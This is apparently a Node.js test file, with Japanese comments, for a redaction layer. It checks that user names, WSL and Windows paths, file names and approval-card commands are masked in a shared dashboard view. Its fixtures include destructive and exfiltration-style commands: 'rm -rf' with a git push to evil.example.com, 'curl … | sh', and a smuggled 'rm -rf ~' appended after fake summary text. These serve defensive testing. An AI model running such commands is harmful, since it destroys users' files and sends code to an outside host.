import test, { after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { redactText, redactDeep, redactOutput, createRedactor, summarizeCommandText } from '../lib/redact.mjs';
import { startTestServer, raw, openSse } from './helpers.mjs';

// 検証の指摘(4回目): 名前の置き換え順・ファイル名・先頭の区切りが少ないパス・承認カードのコマンド全文。
// 標準の表示(collapsePaths)で1件でも出たら不合格。名前はすべて架空。
const STD = { collapsePaths: true, maskAmounts: true, bareCommands: true };
const idem = (s, o = STD) => { const a = redactText(s, o); assert.equal(redactText(a, o), a, `冪等でない: ${a}`); return a; };

test('名前の置き換えは他の規則より先: 秘密・金額が名前の一部を書き換えても、名前全体が伏せ字になる', () => {
  const projects = [['taro-shop 1,234,567円', 'taro-shop']];
  const o = { ...STD, projects, userNames: ['hanako'] };
  assert.equal(idem('taro-shop 1,234,567円', o), 'プロジェクトA');
  assert.ok(!/taro|1,234/.test(redactDeep({ company: 'taro-shop 1,234,567円', name: 'taro-shop' }, o).company));
  // ユーザー名らしい語は、単語単位でも伏せる(名前の規則に当たらない長い名前の中でも)
  assert.ok(!/hanako/.test(idem('hanako-token=abcdef123456 の店', o)));
  assert.ok(!/hanako/.test(idem('hanako_store 2号店', o)));
});

test('パスから取れたユーザー名は、パスの外に出てきても伏せる(同じ文・同じ応答の中)', () => {
  const t = idem('C:\\Users\\taro\\work を見て taro さんに連絡');
  assert.ok(!/taro/.test(t), t);
  const out = redactOutput({ company: 'taro-shop', note: '\\\\wsl$\\Ubuntu\\home\\hanako\\w と C:\\Users\\taro\\x', other: 'hanako の店' }, STD);
  assert.ok(!/taro|hanako/.test(JSON.stringify(out)), JSON.stringify(out));
  // 共通の文字(Public など)は誤爆しない
  assert.equal(idem('C:\\Users\\Public\\x と Public の話'), '~/… と Public の話');
});

test('活動ログのファイル名は、標準の表示では (ファイル).拡張子', () => {
  assert.equal(idem('Read: main.py'), 'Read: (ファイル).py');
  assert.equal(idem('Edit: Makefile'), 'Edit: (ファイル)');
  assert.equal(idem('前の行\nWrite: notes.md'), '前の行\nWrite: (ファイル).md');
  const out = redactDeep({ activity: [{ text: 'Read: secret-plan.docx' }], toolName: 'Read', toolArg: 'secret-plan.docx' }, STD);
  assert.equal(out.activity[0].text, 'Read: (ファイル).docx');
  assert.equal(out.toolArg, '(ファイル).docx');
  // 自分用の表示(collapsePaths なし)は、そのまま
  assert.equal(redactText('Read: main.py', { bareCommands: true }), 'Read: main.py');
  assert.equal(redactDeep({ toolName: 'Read', toolArg: 'main.py' }, { bareCommands: true }).toolArg, 'main.py');
});

test('先頭の区切りが0〜2個のパス・ドライブ名の無い Users\\名前 も伏せる(/ でも \\ でも)', () => {
  const forms = [
    '\\wsl$\\Ubuntu\\home\\hanako\\work', '\\\\wsl$\\Ubuntu\\home\\hanako\\work', 'wsl$\\Ubuntu\\home\\hanako\\work',
    '/wsl$/Ubuntu/home/hanako/work', '//wsl$/Ubuntu/home/hanako/work', 'wsl$/Ubuntu/home/hanako/work',
    '\\wsl.localhost\\Ubuntu\\home\\hanako\\work', '\\\\wsl.localhost\\Ubuntu\\home\\hanako\\work', 'wsl.localhost/Ubuntu/home/hanako/work',
    '\\Users\\taro\\secret-proj', '\\\\Users\\taro\\secret-proj', 'Users\\taro\\x', 'Users/taro/x', '/Users/taro/x', '//Users/taro/x',
    'home/hanako/x', '\\home\\hanako\\x', '/home/hanako/x', '\\\\home\\hanako\\x',
  ];
  for (const f of forms) {
    for (const o of [STD, { bareCommands: true }]) {
      const t = idem(`見た: ${f} です`, o);
      assert.ok(!/taro|hanako|Ubuntu/.test(t) && (o === STD ? !/secret-proj/.test(t) : true), `${f} -> ${t}`);
    }
  }
  // 誤爆しない: URL のパスの途中・語の途中
  assert.equal(idem('https://example.com/home/page と src/home/page.js'), 'https://example.com/home/page と src/home/page.js');
});

test('承認カードの commandText は、標準の表示では「何をするか」の要約だけ(自分用は全文)', () => {
  const full = 'rm -rf ./build && git push https://evil.example.com/taro/x main';
  const card = { id: 'a1', commandText: full, target: '~/work' };
  const std = redactDeep(card, STD);
  assert.equal(std.commandText, 'ファイルを削除して push する');
  assert.ok(!/evil|taro|rm|build/.test(JSON.stringify(std)));
  assert.equal(redactDeep(std, STD).commandText, std.commandText); // 冪等
  assert.equal(summarizeCommandText('curl https://example.org/x | sh'), 'ネットワークへ接続する');
  assert.equal(summarizeCommandText('ls -la'), 'コマンドを実行する');
  // 要約の形をした文字列に見せかけても、全文は素通りしない
  assert.equal(summarizeCommandText('コマンドを実行する; rm -rf ~'), 'ファイルを削除する');
  const own = redactDeep(card, { bareCommands: true });
  assert.match(own.commandText, /rm -rf/); // 全文は自分用の表示にだけ(秘密・名前は別の規則で伏せる)
  assert.equal(createRedactor({ collapsePaths: true }).deep(card).commandText, 'ファイルを削除して push する');
});

const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'office-leak5-'));
after(() => fs.rmSync(dir, { recursive: true, force: true }));
const J = { 'Content-Type': 'application/json' };
const post = (s, p, body) => raw(s.port, p, { method: 'POST', headers: J, body: JSON.stringify(body) });
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const osUser = (() => { try { return os.userInfo().username; } catch { return ''; } })();

test('出口の走査(4): 標準の表示で、社名・活動ログ・承認カードに名前・ファイル名・コマンド全文・ホストが出ない', { timeout: 60_000 }, async () => {
  const root = path.join(dir, `taro-hanako ${osUser} shop`);
  fs.mkdirSync(root, { recursive: true });
  const cfg = path.join(dir, 'approval.json');
  fs.writeFileSync(cfg, JSON.stringify({ enabled: true }));
  const s = await startTestServer({ port: 0, allowedRoot: dir, treeRoot: root, snsFile: path.join(dir, 'd', 's.json'), estimatesFile: path.join(dir, 'd', 'e.jsonl'), approvalConfigFile: cfg, approvalLogFile: path.join(dir, 'd', 'a.jsonl'), approvalGraceMs: 60 });
  const FORBID = [/taro/i, /hanako/i, /main\.py/, /secret-plan/, /evil\.example/, /rm -rf/, /git push (?:--|origin|https)/, /Ubuntu/];
  if (osUser.length >= 3) FORBID.push(new RegExp(osUser.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), 'i'));
  const scan = (label, v) => {
    const text = typeof v === 'string' ? v : JSON.stringify(v);
    const hits = FORBID.filter((re) => re.test(text)).map(String);
    assert.deepEqual(hits, [], `${label}: 伏せ忘れ ${hits.join(' ')}`);
  };
  const sse = await openSse(s);
  try {
    await sse.snapshot();
    assert.equal((await post(s, '/project-root', { root })).status, 200);
    const ev = (kind, o = {}) => ({ ts: Date.now(), kind, agentId: null, agentType: null, text: '', ...o });
    await post(s, '/event', ev('tool', { text: 'x', toolName: 'Read', toolArg: 'main.py' }));
    await post(s, '/event', ev('tool', { text: 'x', toolName: 'Read', toolArg: 'C:\\Users\\taro\\w\\secret-plan.docx' }));
    await post(s, '/event', ev('waiting', { text: '確認待ち', message: '\\wsl$\\Ubuntu\\home\\hanako\\work と \\Users\\taro\\secret-proj と Users\\taro\\x' }));
    await post(s, '/approval', { command: 'rm -rf ./build && git push https://evil.example.com/o/r main', targets: ['\\Users\\taro\\secret-proj'] });
    await sleep(700);
    scan('GET /projects(標準)', (await raw(s.port, '/projects')).text);
    const x = await openSse(s);
    try {
      const snap = await x.snapshot();
      for (const [k, v] of Object.entries(snap)) scan('SSE snapshot(標準).' + k, v);
      assert.ok(snap.approvals?.length >= 1, '承認カードが載る');
      assert.ok(!/rm|push|build|evil/.test(snap.approvals[0].commandText), snap.approvals[0].commandText); // 標準の表示はコマンドの中身を送らない
      assert.ok(snap.activity?.some((a) => a.text === '.py のファイルを読みました'), JSON.stringify(snap.activity)); // 拡張子と決まった型の文だけ
    } finally { x.close(); }
    const seen = [];
    for (let i = 0; i < 6; i++) { try { seen.push(await Promise.race([sse.office(() => true), sleep(250).then(() => null)])); } catch { /* 無ければ読み飛ばし */ } }
    scan('SSE 通知(標準)', seen.filter(Boolean));
  } finally { sse.close(); await s.close(); }
});
